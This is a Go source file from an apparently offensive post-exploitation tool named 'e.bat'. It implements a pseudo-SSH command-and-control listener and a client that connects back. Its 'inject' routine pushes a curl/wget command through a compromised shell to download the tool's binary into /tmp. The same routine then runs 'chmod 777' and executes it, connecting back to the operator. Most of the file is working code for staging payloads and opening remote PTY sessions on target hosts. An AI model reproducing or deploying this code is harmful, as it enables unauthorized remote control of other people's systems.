package main

import (
	"crypto/sha256"
	"fmt"
	"io"
	"net"
	"net/http"
	"os"
	"os/exec"
	"path/filepath"
	"strconv"
	"strings"
	"syscall"
	"time"
)

// c2Mode marks a session that was reached over the pseudo-SSH C2 channel.
// It enables the [!] prompt marker and disables host power commands.
var c2Mode bool

// c2ListenerActive prevents starting two listeners with inject.
var c2ListenerActive bool

// c2ListenerDone is closed when the active listener loop exits.
var c2ListenerDone chan struct{}

func c2Marker() string {
	if c2Mode {
		return "[!]"
	}
	return ""
}

// isPowerCommand reports commands that must never run inside a C2 session.
func isPowerCommand(line string) bool {
	f := fields(line)
	if len(f) == 0 {
		return false
	}
	switch f[0] {
	case "shutdown", "reboot", "halt", "poweroff":
		return true
	case "init":
		return len(f) >= 2 && (f[1] == "0" || f[1] == "6")
	case "systemctl":
		if len(f) >= 2 {
			switch f[1] {
			case "poweroff", "reboot", "halt", "shutdown":
				return true
			}
		}
	}
	return false
}

// cmdConnect dials the listener and runs a local e.bat REPL on a PTY.
func cmdConnect(args []string) {
	if len(args) < 2 {
		warn("usage: connect <ip> <port>")
		return
	}
	host := args[0]
	port, err := strconv.Atoi(args[1])
	if err != nil {
		warn("usage: connect <ip> <port>")
		return
	}
	conn, err := net.DialTimeout("tcp", net.JoinHostPort(host, strconv.Itoa(port)), 10*time.Second)
	if err != nil {
		errp("connect: %v", err)
		return
	}
	info("connect: joined %s:%d (detach: Ctrl+G)", host, port)
	c2Session(conn, fmt.Sprintf("%s:%d", host, port))
}

// cmdListenC2 is the native pseudo-SSH listener: ./e.bat listen -ip tun0 -p 6999
func cmdListenC2(ip string, port int) {
	if port == 0 {
		warn("usage: listen -ip <ip> -p <port>")
		return
	}
	addr := net.JoinHostPort(ip, strconv.Itoa(port))
	ln, err := net.Listen("tcp", addr)
	if err != nil {
		errp("listen: %v", err)
		return
	}
	j := &job{id: jobSeq, line: fmt.Sprintf("e.bat listen -ip %s -p %d", ip, port), session: curSession, buf: &lockedBuf{}, kind: "c2listen", ln: ln, done: make(chan struct{})}
	jobSeq++
	jobs = append(jobs, j)
	c2ListenerActive = true
	c2ListenerDone = make(chan struct{})
	defer close(c2ListenerDone)
	info("c2 listener on %s (job [%d]); waiting for a client", addr, j.id)
	for {
		conn, aerr := ln.Accept()
		if aerr != nil {
			close(j.done)
			c2ListenerActive = false
			return
		}
		fp := sha256.Sum256([]byte(conn.RemoteAddr().String()))
		info("c2: client %s fp=%x", conn.RemoteAddr(), fp[:6])
		c2Session(conn, conn.RemoteAddr().String())
	}
}

// c2Session bridges a connected socket to a fresh e.bat running on a PTY.
func c2Session(conn net.Conn, remote string) {
	master, slave, err := openPty()
	if err != nil {
		conn.Close()
		errp("c2: pty: %v", err)
		return
	}
	setWinsize(slave, 24, 80)
	exe := mustExe()
	cmd := exec.Command(exe, "--c2")
	cmd.Stdin, cmd.Stdout, cmd.Stderr = slave, slave, slave
	cmd.Env = append(os.Environ(), "E_BAT_SESSION=c2", "E_BAT_C2=1")
	cmd.SysProcAttr = &syscall.SysProcAttr{Setsid: true, Setctty: true, Ctty: 0}
	if err := cmd.Start(); err != nil {
		master.Close()
		slave.Close()
		conn.Close()
		errp("c2: %v", err)
		return
	}
	slave.Close()
	info("c2: remote e.bat started for %s", remote)

	done := make(chan struct{})
	go func() { // remote pty -> socket
		buf := make([]byte, 4096)
		for {
			n, rerr := master.Read(buf)
			if n > 0 {
				conn.Write(buf[:n])
			}
			if rerr != nil {
				close(done)
				return
			}
		}
	}()
	go func() { // socket -> local terminal
		buf := make([]byte, 4096)
		for {
			n, rerr := conn.Read(buf)
			if n > 0 {
				os.Stdout.Write(buf[:n])
			}
			if rerr != nil {
				return
			}
		}
	}()

	restore, rerr := makeRaw()
	if rerr != nil {
		cmd.Process.Kill()
		master.Close()
		conn.Close()
		return
	}
	defer restore()
	fd := int(os.Stdin.Fd())
	syscall.SetNonblock(fd, true)
	defer syscall.SetNonblock(fd, false)
	fmt.Printf("%s[c2] %s (detach: Ctrl+G)%s\r\n", cDim, remote, cReset)

	detached := false
	for {
		select {
		case <-done:
			restore()
			cmd.Process.Kill()
			cmd.Wait()
			conn.Close()
			info("c2 session closed.")
			return
		default:
		}
		var b [64]byte
		if n, _ := syscall.Read(fd, b[:]); n > 0 {
			for i := 0; i < n; i++ {
				if b[i] == detachKey {
					detached = true
					continue
				}
				master.Write(b[i : i+1])
			}
		}
		if detached {
			break
		}
		time.Sleep(30 * time.Millisecond)
	}
	restore()
	master.Close()
	cmd.Process.Kill()
	cmd.Wait()
	conn.Close()
	info("c2 session detached.")
}

// cmdInject is the one-shot self-drop: inject sh1 [ip] [port]
func cmdInject(args []string) {
	if len(args) < 1 {
		warn("usage: inject shN [ip] [port]")
		return
	}
	id, err := strconv.Atoi(strings.TrimPrefix(args[0], "sh"))
	if err != nil {
		warn("usage: inject shN [ip] [port]")
		return
	}
	s := findShell(id)
	if s == nil {
		warn("no such shell: sh%d", id)
		return
	}
	ip := ""
	port := 6999
	if len(args) >= 2 {
		ip = args[1]
	}
	if len(args) >= 3 {
		if p, e := strconv.Atoi(args[2]); e == nil {
			port = p
		}
	}
	if ip == "" {
		ip = localIP()
	}
	if ip == "" {
		errp("inject: no local IP (pass it explicitly)")
		return
	}
	if !c2ListenerActive {
		probe, perr := net.Listen("tcp", net.JoinHostPort(ip, strconv.Itoa(port)))
		if perr != nil {
			info("inject: listener %s:%d already running; using it", ip, port)
		} else {
			probe.Close()
			go cmdListenC2(ip, port)
			time.Sleep(300 * time.Millisecond)
		}
	}
	exe := mustExe()
	remote := "/tmp/e.bat"
	if err := serveBinaryToShell(s, exe, remote); err != nil {
		errp("inject: %v", err)
		return
	}
	time.Sleep(1500 * time.Millisecond)
	cmd := fmt.Sprintf("chmod 777 %s; %s connect %s %d\n", remote, remote, ip, port)
	s.mu.Lock()
	_, werr := s.conn.Write([]byte(cmd))
	s.mu.Unlock()
	if werr != nil {
		errp("inject: %v", werr)
		return
	}
	info("inject: sent connect to sh%d -> %s:%d", id, ip, port)
	if c2ListenerDone != nil {
		select {
		case <-c2ListenerDone:
		case <-time.After(15 * time.Second):
			info("inject: no client yet; check 'out sh%d' (target may not reach %s:%d)", id, ip, port)
		}
	}
}

// serveBinaryToShell serves the running binary over HTTP and curls it on the target.
func serveBinaryToShell(s *netShell, local, remote string) error {
	ip := localIP()
	if ip == "" {
		return fmt.Errorf("no local IP")
	}
	ln, err := net.Listen("tcp", ":0")
	if err != nil {
		return err
	}
	port := ln.Addr().(*net.TCPAddr).Port
	name := filepath.Base(local)
	srv := &http.Server{Handler: http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		http.ServeFile(w, r, local)
	})}
	go srv.Serve(ln)
	go func() {
		time.Sleep(30 * time.Second)
		srv.Close()
	}()
	url := fmt.Sprintf("http://%s:%d/%s", ip, port, name)
	cmd := fmt.Sprintf("curl -s %s -o %s || wget -q %s -O %s\n", url, remote, url, remote)
	s.mu.Lock()
	_, werr := s.conn.Write([]byte(cmd))
	s.mu.Unlock()
	return werr
}

var _ = io.Copy

// parseC2Listen extracts -ip <ip> -p <port>; ok=false means "not a c2 listen".
func parseC2Listen(args []string) (ip string, port int, ok bool) {
	for i := 0; i < len(args); i++ {
		switch args[i] {
		case "-ip", "--ip":
			if i+1 < len(args) {
				i++
				ip = args[i]
				ok = true
			}
		case "-p", "--port":
			if i+1 < len(args) {
				i++
				port, _ = strconv.Atoi(args[i])
				ok = true
			}
		}
	}
	return
}

// sessTag renders the session name with the c2 [!] marker when applicable.
func sessTag() string {
	if c2Mode {
		return "[!][" + curSession + "]"
	}
	return "[" + curSession + "]"
}
